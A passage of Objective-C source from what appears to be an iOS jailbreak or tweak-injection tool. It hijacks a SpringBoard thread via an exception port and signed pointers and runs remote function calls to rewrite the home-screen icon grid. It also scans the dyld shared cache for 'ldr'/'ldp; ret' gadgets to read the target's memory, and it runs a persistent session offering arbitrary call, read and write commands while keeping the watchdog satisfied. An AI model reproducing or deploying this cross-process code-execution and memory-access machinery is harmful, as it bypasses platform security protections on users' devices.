    if (!objcMsgSend || !mallocFn || !setjmpFn || !difftimeFn ||
        !runLoopFn || !objcGetClassFn || !selRegisterNameFn ||
        !runLoopMode) {
        if (error) *error = RCError(171,
            @"five-icon call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            @"kCFRunLoopDefaultMode")) return NO;

    enum {
        FIVE_STR_SBICONCONTROLLER = 0,
        FIVE_STR_NSSTRING,
        FIVE_STR_ROOT_LOCATION,
        FIVE_SEL_SHARED_INSTANCE,
        FIVE_SEL_ICON_MANAGER,
        FIVE_SEL_DOCK_LIST_VIEW,
        FIVE_SEL_ROOT_FOLDER,
        FIVE_SEL_LIST_COUNT,
        FIVE_SEL_LIST_AT_INDEX,
        FIVE_SEL_MODEL,
        FIVE_SEL_ICON_LIST_MODEL,
        FIVE_SEL_GRID_SIZE,
        FIVE_SEL_SET_GRID_SIZE,
        FIVE_SEL_LAYOUT,
        FIVE_SEL_LAYOUT_CONFIGURATION,
        FIVE_SEL_SET_PORTRAIT_COLUMNS,
        FIVE_SEL_SET_NEEDS_LAYOUT,
        FIVE_SEL_LIST_LAYOUT_PROVIDER,
        FIVE_SEL_LAYOUT_FOR_ICON_LOCATION,
        FIVE_SEL_STRING_WITH_UTF8,
        FIVE_NAME_COUNT,
    };
    static const char *names[] = {
        "SBIconController",
        "NSString",
        "SBIconLocationRoot",
        "sharedInstance",
        "iconManager",
        "dockListView",
        "rootFolderController",
        "iconListViewCount",
        "iconListViewAtIndex:",
        "model",
        "iconListModel",
        "gridSize",
        "setGridSize:",
        "layout",
        "layoutConfiguration",
        "setNumberOfPortraitColumns:",
        "setNeedsLayout",
        "listLayoutProvider",
        "layoutForIconLocation:",
        "stringWithUTF8String:",
    };
    _Static_assert(sizeof(names) / sizeof(names[0]) == FIVE_NAME_COUNT,
                   "five-icon name table mismatch");
    char table[0x400] = {0};
    size_t offsets[FIVE_NAME_COUNT] = {0};
    size_t length = 0;
    for (int i = 0; i < FIVE_NAME_COUNT; ++i) {
        size_t n = strlen(names[i]) + 1;
        if (length + n > sizeof(table)) {
            if (error) *error = RCError(172, @"five-icon name table full");
            return NO;
        }
        offsets[i] = length;
        memcpy(table + length, names[i], n);
        length += n;
    }

    uint64_t arguments[8] = {0};
    uint64_t result = 0;
    arguments[0] = sizeof(table);
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, arguments, 1,
            NULL, 0, &result, logger, error, @"five-icon-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(173, @"five-icon target malloc failed");
        return NO;
    }
    if (!RCDuoWriteTargetTable(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, buffer, table, length,
            setjmpFn, logger, error)) return NO;

    uint64_t sbClass = 0, nsClass = 0;
    arguments[0] = buffer + offsets[FIVE_STR_SBICONCONTROLLER];
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcGetClassFn, arguments,
            1, NULL, 0, &sbClass, logger, error, @"five-icon-class-SB"))
        return NO;
    nsClass = RCDuoClass(signer, "NSString");
    if (!nsClass) {
        arguments[0] = buffer + offsets[FIVE_STR_NSSTRING];
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcGetClassFn,
                arguments, 1, NULL, 0, &nsClass, logger, error,
                @"five-icon-class-NSString")) return NO;
    }
    if (!sbClass || !nsClass) {
        if (error) *error = RCError(174,
            @"five-icon class resolution failed");
        return NO;
    }

    uint64_t selectors[FIVE_NAME_COUNT] = {0};
    int targetSelectorCount = 0;
    for (int i = FIVE_SEL_SHARED_INSTANCE; i < FIVE_NAME_COUNT; ++i) {
        uint64_t localSelector = RCDuoSelector(signer, names[i]);
        if (localSelector) {
            selectors[i] = localSelector;
            continue;
        }
        arguments[0] = buffer + offsets[i];
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, selRegisterNameFn,
                arguments, 1, NULL, 0, &result, logger, error,
                [NSString stringWithFormat:@"five-icon-sel-%d", i])) return NO;
        if (!result) {
            if (error) *error = RCError(175,
                [NSString stringWithFormat:@"five-icon selector %s failed",
                    names[i]]);
            return NO;
        }
        selectors[i] = result;
        if (++targetSelectorCount % 4 == 0 &&
            !RCDuoFiveIconCheckin(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                difftimeFn, runLoopFn, runLoopMode, logger, error,
                [NSString stringWithFormat:@"five-icon-checkin-sel-%d", i]))
            return NO;
    }
    if (!RCDuoFiveIconCheckin(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"five-icon-checkin-selectors"))
        return NO;
    RCDuoFiveIconSels sels = {
        .model = selectors[FIVE_SEL_MODEL],
        .iconListModel = selectors[FIVE_SEL_ICON_LIST_MODEL],
        .gridSize = selectors[FIVE_SEL_GRID_SIZE],
        .setGridSize = selectors[FIVE_SEL_SET_GRID_SIZE],
        .layout = selectors[FIVE_SEL_LAYOUT],
        .layoutConfiguration = selectors[FIVE_SEL_LAYOUT_CONFIGURATION],
        .setPortraitColumns = selectors[FIVE_SEL_SET_PORTRAIT_COLUMNS],
        .setNeedsLayout = selectors[FIVE_SEL_SET_NEEDS_LAYOUT],
    };

    uint64_t ctrl = 0, mgr = 0, dock = 0, provider = 0, nsRoot = 0;
    uint64_t homeLayout = 0, homeCfg = 0, root = 0, count = 0;
    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, sbClass, selectors[FIVE_SEL_SHARED_INSTANCE], 0,
            0,0,0,0, &ctrl, logger, error, @"five-icon:sharedInstance"))
        return NO;
    if (!ctrl) {
        if (error) *error = RCError(176, @"SBIconController sharedInstance nil");
        return NO;
    }
    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, ctrl, selectors[FIVE_SEL_ICON_MANAGER], 0,
            0,0,0,0, &mgr, logger, error, @"five-icon:iconManager"))
        return NO;
    if (!mgr) {
        if (error) *error = RCError(177, @"SBIconController iconManager nil");
        return NO;
    }

    // Home layout provider: SBIconLocationRoot layout configuration.
    if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, mgr, selectors[FIVE_SEL_LIST_LAYOUT_PROVIDER], 0,
            0,0,0,0, &provider, logger, error,
            @"five-icon:listLayoutProvider") && provider) {
        if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, nsClass, selectors[FIVE_SEL_STRING_WITH_UTF8], 1,
                buffer + offsets[FIVE_STR_ROOT_LOCATION],0,0,0, &nsRoot,
                logger, error, @"five-icon:stringWithUTF8String") && nsRoot) {
            if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    objcMsgSend, provider,
                    selectors[FIVE_SEL_LAYOUT_FOR_ICON_LOCATION], 1, nsRoot,0,0,0,
                    &homeLayout, logger, error,
                    @"five-icon:layoutForIconLocation") && homeLayout) {
                if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, objcMsgSend, homeLayout,
                        selectors[FIVE_SEL_LAYOUT_CONFIGURATION], 0, 0,0,0,0,
                        &homeCfg, logger, error,
                        @"five-icon:homeLayoutConfiguration") && homeCfg) {
                    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                            targetOriginalOptions, exceptionPort, pending,
                            pendingActive, objcMsgSend, homeCfg,
                            selectors[FIVE_SEL_SET_PORTRAIT_COLUMNS], 1, 5,
                            0,0,0, NULL, logger, error,
                            @"five-icon:homePortraitColumns")) return NO;
                }
            }
        }
    }

    if (!RCDuoFiveIconCheckin(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"five-icon-checkin-provider"))
        return NO;

    // Every home-screen page model gets five columns.
    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, mgr, selectors[FIVE_SEL_ROOT_FOLDER], 0, 0,0,0,0,
            &root, logger, error, @"five-icon:rootFolderController"))
        return NO;
    if (root) {
        if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, root, selectors[FIVE_SEL_LIST_COUNT], 0, 0,0,0,0,
                &count, logger, error, @"five-icon:iconListViewCount"))
            return NO;
        if (count > 64) count = 64;
        for (uint64_t page = 0; page < count; ++page) {
            uint64_t listView = 0;
            if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    objcMsgSend, root, selectors[FIVE_SEL_LIST_AT_INDEX], 1,
                    page,0,0,0, &listView, logger, error,
                    [NSString stringWithFormat:@"five-icon:page-%llu-list",
                        page])) return NO;
            if (!listView) continue;
            if (!RCDuoPatchIconListView(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    objcMsgSend, listView, &sels, 5, logger, error,
                    [NSString stringWithFormat:@"home[%llu]", page])) return NO;
            if (!RCDuoFiveIconCheckin(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    difftimeFn, runLoopFn, runLoopMode, logger, error,
                    [NSString stringWithFormat:@"five-icon-checkin-page-%llu",
                        page])) return NO;
        }
    }

    // Dock list view, if the icon manager exposes one.
    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, mgr, selectors[FIVE_SEL_DOCK_LIST_VIEW], 0, 0,0,0,0,
            &dock, logger, error, @"five-icon:dockListView")) return NO;
    if (!dock) {
        if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, ctrl, selectors[FIVE_SEL_DOCK_LIST_VIEW], 0,
                0,0,0,0, &dock, logger, error,
                @"five-icon:controllerDockListView")) return NO;
    }
    if (dock) {
        if (!RCDuoPatchIconListView(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, dock, &sels, 5, logger, error, @"dock"))
            return NO;
    }
    if (!RCDuoFiveIconCheckin(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"five-icon-checkin-dock"))
        return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, 2, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"five-icon")) return NO;
    RCLog(logger,
          @"RC DUO FIVE_ICON PASS homePages=%llu dock=0x%016llx columns=5",
          count, dock);
    return YES;
}

// Find a tiny shared-cache load gadget that returns a qword from a target
// address. The app and SpringBoard run the same dyld shared cache; the Duo
// dispatcher translates the local shared-cache address into the target slide.
// This is the read half of the new target-side memory carrier. No kernel
// VM-map read is used here.
static uint64_t RCDuoFindTargetLoadGadget(uint8_t *argumentRegister,
                                           uint64_t *localAddress,
                                           NSError **error) {
    static uint64_t cached = 0;
    static uint8_t cachedArg = 0;
    if (cached && localAddress && argumentRegister) {
        *localAddress = cached;
        *argumentRegister = cachedArg;
        return cached;
    }
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t i = 0; i < imageCount; ++i) {
        const char *name = _dyld_get_image_name(i);
        if (!name ||
            (!strstr(name, "/usr/lib/") && !strstr(name, "/System/Library/"))) {
            continue;
        }
        const struct mach_header_64 *hdr =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!hdr || hdr->magic != MH_MAGIC_64) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *cmd =
            (const struct load_command *)((const uint8_t *)hdr + sizeof(*hdr));
        for (uint32_t c = 0; c < hdr->ncmds; ++c) {
            if (cmd->cmd != LC_SEGMENT_64) {
                if (!cmd->cmdsize) break;
                cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                    cmd->cmdsize);
                continue;
            }
            const struct segment_command_64 *seg =
                (const struct segment_command_64 *)cmd;
            if (!(seg->initprot & VM_PROT_EXECUTE) || seg->filesize < 8) {
                if (!cmd->cmdsize) break;
                cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                    cmd->cmdsize);
                continue;
            }
            const uint8_t *base =
                (const uint8_t *)(uintptr_t)(slide + seg->vmaddr);
            uint64_t bytes = seg->filesize;
            for (uint64_t off = 0; off + 8 <= bytes; off += 4) {
                uint32_t second = 0;
                memcpy(&second, base + off + 4, sizeof(second));
                if (second != UINT32_C(0xD65F03C0)) continue; /* ret */
                uint32_t first = 0;
                memcpy(&first, base + off, sizeof(first));
                for (uint8_t n = 0; n < 8; ++n) {
                    if (first != (UINT32_C(0xF9400000) | ((uint32_t)n << 5)))
                        continue;
                    uint64_t gadget = (uint64_t)(uintptr_t)(base + off);
                    if (localAddress) *localAddress = gadget;
                    if (argumentRegister) *argumentRegister = n;
                    cached = gadget;
                    cachedArg = n;
                    return gadget;
                }
            }
            if (!cmd->cmdsize) break;
            cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                cmd->cmdsize);
        }
    }
    if (error) *error = RCError(182,
        @"no shared-cache load gadget (ldr x0,[xN]; ret) was found");
    return 0;
}

/* Same search as RCDuoFindTargetLoadGadget, for "ldp x0, x1, [xN]; ret"
 * (N in x2..x7, so the base is not one of the destinations). One remote call
 * then returns 16 bytes instead of 8. Returns 0 when none exists; callers
 * fall back to the 8-byte gadget. */
static uint64_t RCDuoFindTargetPairLoadGadget(uint8_t *argumentRegister) {
    static dispatch_once_t once;
    static uint64_t cached = 0;
    static uint8_t cachedArg = 0;
    dispatch_once(&once, ^{
        uint32_t imageCount = _dyld_image_count();
        for (uint32_t i = 0; i < imageCount && !cached; ++i) {
            const char *name = _dyld_get_image_name(i);
            if (!name || (!strstr(name, "/usr/lib/") &&
                          !strstr(name, "/System/Library/"))) continue;
            const struct mach_header_64 *hdr =
                (const struct mach_header_64 *)_dyld_get_image_header(i);
            if (!hdr || hdr->magic != MH_MAGIC_64) continue;
            intptr_t slide = _dyld_get_image_vmaddr_slide(i);
            const struct load_command *cmd = (const struct load_command *)
                ((const uint8_t *)hdr + sizeof(*hdr));
            for (uint32_t c = 0; c < hdr->ncmds && !cached; ++c) {
                if (cmd->cmd == LC_SEGMENT_64) {
                    const struct segment_command_64 *seg =
                        (const struct segment_command_64 *)cmd;
                    if ((seg->initprot & VM_PROT_EXECUTE) &&
                        seg->filesize >= 8) {
                        const uint8_t *base = (const uint8_t *)(uintptr_t)
                            (slide + seg->vmaddr);
                        for (uint64_t off = 0;
                             off + 8 <= seg->filesize && !cached; off += 4) {
                            uint32_t second = 0, first = 0;
                            memcpy(&second, base + off + 4, sizeof(second));
                            if (second != UINT32_C(0xD65F03C0)) continue;
                            memcpy(&first, base + off, sizeof(first));
                            for (uint8_t n = 2; n < 8; ++n) {
                                /* LDP x0, x1, [xN] (64-bit, imm7 = 0) */
                                if (first != (UINT32_C(0xA9400000) |
                                              (UINT32_C(1) << 10) |
                                              ((uint32_t)n << 5))) continue;
                                cached = (uint64_t)(uintptr_t)(base + off);
                                cachedArg = n;
                                break;
                            }
                        }
                    }
                }
                if (!cmd->cmdsize) break;
                cmd = (const struct load_command *)((const uint8_t *)cmd +
                                                    cmd->cmdsize);
            }
        }
    });
    if (argumentRegister) *argumentRegister = cachedArg;
    return cached;
}

// Probe target-side memory access from inside a Duo target session. The
// target mallocs and memsets its own buffer; the app reads it back through the
// load gadget. This validates the carrier the static-tweak r_* layer needs,
// without any kernel VM-map/page-mapping operation.
static BOOL RCDuoRunMemoryProbe(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger, NSError **error) {
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    if (!mallocFn || !memsetFn) {
        if (error) *error = RCError(177,
            @"memory-probe target malloc/memset was unavailable");
        return NO;
    }

    uint8_t gadgetArg = 0;
    uint64_t gadget = RCDuoFindTargetLoadGadget(&gadgetArg, NULL, error);
    if (!gadget) return NO;
    RCLog(logger, @"RC DUO LOAD_GADGET local=0x%016llx arg=x%u",
          gadget, (unsigned)gadgetArg);

    uint64_t arguments[8] = {0x40, 0, 0, 0, 0, 0, 0, 0};
    uint64_t targetBuffer = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, arguments, 1,
            NULL, 0, &targetBuffer, logger, error,
            @"memory-probe:target-malloc")) {
        return NO;
    }
    if (!targetBuffer) {
        if (error) *error = RCError(178,
            @"memory-probe target malloc returned NULL");
        return NO;
    }
    RCLog(logger, @"RC DUO MEMORY_PROBE targetBuffer=0x%016llx",
          targetBuffer);

    uint64_t fillArgs[8] = {targetBuffer, 0x5a, 0x40, 0, 0, 0, 0, 0};
    uint64_t fillResult = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, memsetFn, fillArgs, 3,
            NULL, 0, &fillResult, logger, error,
            @"memory-probe:target-memset")) {
        return NO;
    }

    uint64_t readArgs[8] = {0, 0, 0, 0, 0, 0, 0, 0};
    readArgs[gadgetArg] = targetBuffer;
    uint64_t firstQword = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, gadget, readArgs, 8,
            NULL, 0, &firstQword, logger, error,
            @"memory-probe:gadget-read0")) {
        return NO;
    }
    uint64_t expected = UINT64_C(0x5a5a5a5a5a5a5a5a);
    RCLog(logger,
          @"RC DUO MEMORY_PROBE target=0x%016llx read0=0x%016llx expected=0x%016llx",
          targetBuffer, firstQword, expected);
    if (firstQword != expected) {
        if (error) *error = RCError(183,
            @"memory-probe load gadget read the wrong value");
        return NO;
    }

    uint64_t fillArgs2[8] = {targetBuffer, 0xa5, 0x40, 0, 0, 0, 0, 0};
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, memsetFn, fillArgs2, 3,
            NULL, 0, &fillResult, logger, error,
            @"memory-probe:target-memset2")) {
        return NO;
    }
    readArgs[gadgetArg] = targetBuffer + 0x38;
    uint64_t lastQword = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, gadget, readArgs, 8,
            NULL, 0, &lastQword, logger, error,
            @"memory-probe:gadget-read1")) {
        return NO;
    }
    if (lastQword != UINT64_C(0xa5a5a5a5a5a5a5a5)) {
        if (error) *error = RCError(184,
            @"memory-probe second write/readback did not persist");
        return NO;
    }
    RCLog(logger,
          @"RC DUO MEMORY_PROBE PASS target=0x%016llx gadgetArg=x%u first=0x%016llx last=0x%016llx",
          targetBuffer, (unsigned)gadgetArg, firstQword, lastQword);
    return YES;
}

// ---------------------------------------------------------------------------
// Persistent general Duo session
//
// The app-side static tweaks run synchronously on their own thread. The Duo
// target state (signer, parked target thread, exception port, pending return
// trap) lives on this session thread instead. The session thread waits on a
// condition for target calls and memory commands, executes them against the
// parked target, and returns results to the app-side caller. Nothing in the
// legacy kernel VM-map path is used here.
// ---------------------------------------------------------------------------

typedef enum {
    RCDuoGeneralCommandNone = 0,
    RCDuoGeneralCommandCallName,
    RCDuoGeneralCommandCallAddress,
    RCDuoGeneralCommandRead,
    RCDuoGeneralCommandWrite,
    RCDuoGeneralCommandRunLoop,
} RCDuoGeneralCommandKind;

typedef struct {
    pthread_mutex_t apiMutex;
    pthread_mutex_t mutex;
    pthread_cond_t cond;
    BOOL initialized;
    BOOL threadStarted;
    BOOL everReady;
    BOOL ready;
    BOOL failed;
    BOOL active;
    BOOL stop;
    BOOL commandPending;
    BOOL commandDone;
    BOOL commandOK;
    BOOL livePump;
    unsigned livePumpMs;
    RCDuoGeneralCommandKind commandKind;
    char name[256];
    uint64_t address;
    uint64_t args[8];
    uint64_t targetAddress;
    void *buffer;
    size_t size;
    uint64_t result;
    int errorCode;
    char errorMessage[512];
    pid_t targetPID;
    char targetProcessName[32];
    uint64_t generation;
    pthread_t thread;
} RCDuoGeneralSessionState;

static RCDuoGeneralSessionState gRCDuoGeneral;
static pthread_once_t gRCDuoGeneralInitOnce = PTHREAD_ONCE_INIT;
static __strong krw_log_block_t gRCDuoGeneralLogger;
static _Atomic uint64_t gRCDuoGeneralGeneration = 0;
static _Atomic BOOL gRCDuoGeneralStartStalled;

static void RCDuoGeneralInitOnce(void) {
    pthread_mutex_init(&gRCDuoGeneral.apiMutex, NULL);
    pthread_mutex_init(&gRCDuoGeneral.mutex, NULL);
    pthread_cond_init(&gRCDuoGeneral.cond, NULL);
    gRCDuoGeneral.initialized = YES;
}

static void RCDuoGeneralStoreErrorLocked(int code, NSError *error) {
    gRCDuoGeneral.errorCode = code ?: 199;
    const char *message = error.localizedDescription.UTF8String;
    snprintf(gRCDuoGeneral.errorMessage, sizeof(gRCDuoGeneral.errorMessage),
             "%s", message ?: "Duo general session failed");
}

static BOOL RCDuoGeneralReadTarget(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t gadget, uint8_t gadgetArg,
    uint64_t address, void *buffer, size_t size,
    krw_log_block_t logger, NSError **error) {
    if (!size) return YES;
    uint8_t *dst = (uint8_t *)buffer;
    size_t offset = 0;
    uint8_t pairArg = 0;
    const uint64_t pairGadget = RCDuoFindTargetPairLoadGadget(&pairArg);
    while (offset < size) {
        uint64_t current = address + (uint64_t)offset;
        uint64_t aligned = current & ~UINT64_C(7);
        size_t base = (size_t)(current - aligned);
        /* Load 16 bytes only when the second word holds requested bytes, so
         * the target never reads past the caller's range (an unmapped next
         * page would crash SpringBoard). */
        const BOOL pair = pairGadget && base + (size - offset) > 8;
        uint64_t words[2] = {0, 0};
        uint64_t args[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        args[pair ? pairArg : gadgetArg] = aligned;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive,
                pair ? pairGadget : gadget, args, 8,
                NULL, 0, &words[0], logger, error,
                pair ? @"general-session:read16" : @"general-session:read")) {
            return NO;
        }
        if (pair) words[1] = gRCDuoLastReturnX1;
        uint8_t bytes[16];
        memcpy(bytes, words, sizeof(bytes));
        const size_t span = pair ? 16 : 8;
        size_t count = size - offset;
        if (count > span - base) count = span - base;
        memcpy(dst + offset, bytes + base, count);
        offset += count;
    }
    return YES;
}

static BOOL RCDuoGeneralWriteTarget(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t scratch, uint64_t setjmpFn, uint64_t memcpyFn,
    uint64_t address, const void *buffer, size_t size,
    krw_log_block_t logger, NSError **error) {
    const uint8_t *src = (const uint8_t *)buffer;
    size_t offset = 0;
    while (offset < size) {
        size_t count = size - offset;
        if (count > 80) count = 80;
        if (!RCDuoWriteTargetTable(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                scratch, src + offset, count, setjmpFn, logger, error)) {
            return NO;
        }
        uint64_t args[8] = {address + (uint64_t)offset, scratch,
                            (uint64_t)count, 0, 0, 0, 0, 0};
        uint64_t result = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                memcpyFn, args, 3, NULL, 0, &result, logger, error,
                @"general-session:write-memcpy")) {
            return NO;
        }
        offset += count;
    }
    return YES;
}

typedef struct {
    BOOL usable;
    /* After a break in which the run loop returned early: held time at which to
     * try the next one. 0 = at RCDuoHoldBudgetSeconds, as usual. */
    double retryAt;
    uint64_t difftimeFn, runLoopFn, runLoopMode;
    /* For the main-queue probe; 0 = not available, only the time counts. */
    uint64_t msgSendFn, operationClass, queueClass;
} RCDuoGeneralRelease;

static RCDuoGeneralRelease RCDuoGeneralReleasePrepare(
    RCDuoPACSigner *signer, krw_log_block_t logger) {
    RCDuoGeneralRelease release = {0};
    void *modeSymbol = dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t mode = modeSymbol ? *(uint64_t *)modeSymbol : 0;
    NSError *error = nil;
    release.difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    release.runLoopFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                   "CFRunLoopRunInMode");
    /* Terminus PR #22: on the A15 (iPhone14,2) a nested run loop does not
     * refresh the watchdog check-in, so only the hold limit applies there. */
    release.usable =
        KRWDuoRemoteCallCurrentTarget() !=
            KRWDuoRemoteCallTarget24A446H18Phone14 &&
        release.difftimeFn && release.runLoopFn && mode &&
        RCDuoTranslateSharedCacheAddress(signer, mode, NO,
            &release.runLoopMode, &error, @"kCFRunLoopDefaultMode") &&
        release.runLoopMode;
    release.msgSendFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                   "objc_msgSend");
    release.operationClass = RCDuoClass(signer, "NSOperation");
    release.queueClass = RCDuoClass(signer, "NSOperationQueue");
    RCLog(logger,
          @"RC DUO GENERAL_HOLD release=%d probe=%d budget_s=%d limit_s=%d error=%@",
          release.usable, release.msgSendFn && release.operationClass &&
              release.queueClass,
          RCDuoHoldBudgetSeconds, RCDuoHoldLimitSeconds,
          error.localizedDescription ?: @"none");
    return release;
}

/*
 * Called between commands once the hold budget is used up. Runs SpringBoard's
 * main run loop as a remote call, so its watchdog check-in and pending UI work
 * get served. NO ends the session, which gives the thread back.
 */
static BOOL RCDuoGeneralReleaseHold(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    RCDuoGeneralRelease *release, krw_log_block_t logger, NSError **error) {
    if (!RCDuoTargetCheck(logger, error, @"general-session:release")) return NO;
    const double held = RCDuoHeldSeconds();
    if (release->usable) {
#define RC_RELEASE_MSG(receiver, selector, count, arg, result) \
        RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions, \
            exceptionPort, pending, pendingActive, release->msgSendFn, \
            receiver, selector, count, arg, 0, 0, 0, result, logger, error)
        /* Giving the thread back is what the limit asks for: do not refuse. */
        gRCDuoHoldLimitActive = NO;
        /* An empty operation on the main queue: it finishes only if the queue
         * the watchdog waits on really runs during the break. */
        uint64_t operation = 0, queue = 0;
        BOOL ok = YES;
        if (release->msgSendFn && release->operationClass &&
            release->queueClass) {
            ok = RC_RELEASE_MSG(release->operationClass, "new", 0, 0,
                                &operation) &&
                RC_RELEASE_MSG(release->queueClass, "mainQueue", 0, 0, &queue);
            if (ok && operation && queue)
                ok = RC_RELEASE_MSG(queue, "addOperation:", 1, operation, NULL);
        }
        const BOOL probing = operation && queue;
        BOOL served = NO, returnedEarly = NO;
        double ran = 0;
        int tries = 0;
        while (ok && !served && !returnedEarly &&
               tries < RCDuoHoldReleaseTries) {
            const uint64_t start = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
            ok = RCDuoRemotePhasePause(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                RCDuoHoldReleaseSeconds, release->difftimeFn,
                release->runLoopFn, release->runLoopMode, logger, error,
                @"general-session:release");
            const double part = (double)(clock_gettime_nsec_np(
                CLOCK_UPTIME_RAW) - start) / 1e9;
            ran += part;
            tries++;
            /* A run loop that returned at once served nothing. */
            returnedEarly = part < RCDuoHoldReleaseSeconds / 2.0;
            if (!ok || returnedEarly) break;
            served = YES;
            if (probing) {
                uint64_t finished = 0;
                ok = RC_RELEASE_MSG(operation, "isFinished", 0, 0, &finished);
                served = (finished & 0xff) != 0;
            }
        }
        if (ok && operation)
            ok = RC_RELEASE_MSG(operation, "release", 0, 0, NULL);
#undef RC_RELEASE_MSG
        gRCDuoHoldLimitActive = YES;
        if (!ok) return NO;
        /* A full slice without the main queue running: it is stuck, and more
         * breaks don't help. A run loop that returned early says nothing about
         * the queue (UIKit stops it during transitions): let queued calls go on
         * and try again in a second, up to the hold limit. */
        release->usable = served || returnedEarly;
        release->retryAt = served ? 0 : RCDuoHeldSeconds() + 1.0;
        RCLog(logger,
              @"RC DUO GENERAL_RELEASE held_s=%.1f ran_s=%.1f tries=%d probe=%d served=%d",
              held, ran, tries, probing, served);
        /* Not served: the time held keeps counting towards the limit. */
        if (served) gRCDuoHeldSinceNs = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
    }
    if (RCDuoHeldSeconds() < RCDuoHoldLimitSeconds) return YES;
    atomic_store(&gRCDuoTargetLoss, KRWDuoSessionLossHeldTooLong);
    if (error) *error = RCError(232, [NSString stringWithFormat:
        @"SpringBoard's main thread was held for %.0f seconds", held]);
    return NO;
}

/*
 * Runs the main run loop for about milliseconds, on a caller's request. d0
 * carries the time: difftime puts the number there and ldexp divides it by
